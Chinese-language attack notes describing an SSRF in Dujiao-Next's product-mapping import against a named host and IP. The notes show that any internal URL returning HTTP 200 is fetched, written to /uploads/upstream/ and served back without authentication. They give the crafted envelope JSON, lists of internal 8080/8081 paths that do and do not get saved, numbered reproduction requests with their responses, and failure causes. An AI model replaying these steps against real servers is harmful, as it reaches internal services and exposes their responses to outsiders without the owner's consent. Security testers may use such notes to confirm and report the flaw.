# Dujiao-Next import SSRF 自闭环上游打法（含 8080 落盘通道修正）

## 前置条件
- 超管 JWT（tokenA）
- product-mappings connection 的 base_url 指向 faka 自身 upload 落地的匿名 200 信封 JSON URL（?x= 吸后缀）
- 信封 `{"ok":true,"product":{...,"images":[A,B]}}`，A=公网 marker 兜底（保证 import 成功）
- 验证环境：curl --socks5 127.0.0.1:7891 --resolve faka.005077.xyz:443:173.249.200.229

## 核心判据（修正版）
DownloadImage 对目标 URL **只看 HTTP 状态码**：只要回 200 就 io.Copy 落盘 `/uploads/upstream/<uuid>.jpg` 并匿名回显，**即使 body 是业务层 401 JSON 也照落**。此前「8080 无落地通道」的结论实为「路径非 200」——不是端口不通。

- ✅ 落盘（8080 回 HTTP 200 + body 401 JSON 116B）：
  - GET /api/v1/admin/settings
  - GET /api/v1/admin/products?page=1
  - GET /api/v1/admin/authz/me
- ❌ 不落盘（8080 直连 404）：/healthz、/openapi.json、/swagger/index.html、/metrics、/api/v1/settings、ping
- ⚠️ http://127.0.0.1:8080/（472B SPA，text/html）import 成功但 B 原样保留——疑似 text/html 被跳过
- ❌ 172.17.0.1:8081 bepusdt 匿名面全 404，无 200 路由不落盘
- 边界：落盘的 admin 响应均为 `{"status_code":401,"msg":"缺少 Authorization header"}`（116B），管理数据本体未被匿名读到

## 复现步骤
1. **import 打点**：`POST /api/v1/admin/product-mappings/import`，body `{"connection_id":669,"upstream_product_id":37}`，信封 images[1]=`http://127.0.0.1:8080/api/v1/admin/settings`
   - 响应 `{"status_code":0,"data":{"local_product_id":1012,...}}`
2. **确认落盘**：`GET /api/v1/admin/products/1012` → images 出现 `/uploads/upstream/112372b1-69dd-469a-9dcb-c4aaef37ca48.jpg`
3. **匿名回显**：`GET https://<host>/uploads/upstream/112372b1-69dd-469a-9dcb-c4aaef37ca48.jpg`（无鉴权）→ HTTP 200 / 116B 401 JSON 原文

## 阳性对照
- A/B 公网 marker（39B）双落盘
- `http://127.0.0.1/` 58286B aaPanel 停站页落盘
- 基线：带 token GET /api/v1/admin/authz/me → 200 is_super:true；裸打 401

## 失败常见原因
1. 目标路径返回 404（而非 200）→ 不落盘，别误判端口封闭
2. 目标返回 text/html → 可能被跳过，B 原样保留
3. import 信封 A 不是公网 200 marker → import 本身失败
4. 8080 上只测了 /healthz 等路径 → 全 404，换 /api/v1/admin/* 路径

证据目录：/opt/artex/data/tasks/15/i16398s/i16541r/imp8080/（needles_result.txt、B_*.jpg、needles.sh、local200check.txt、imp2-5.json）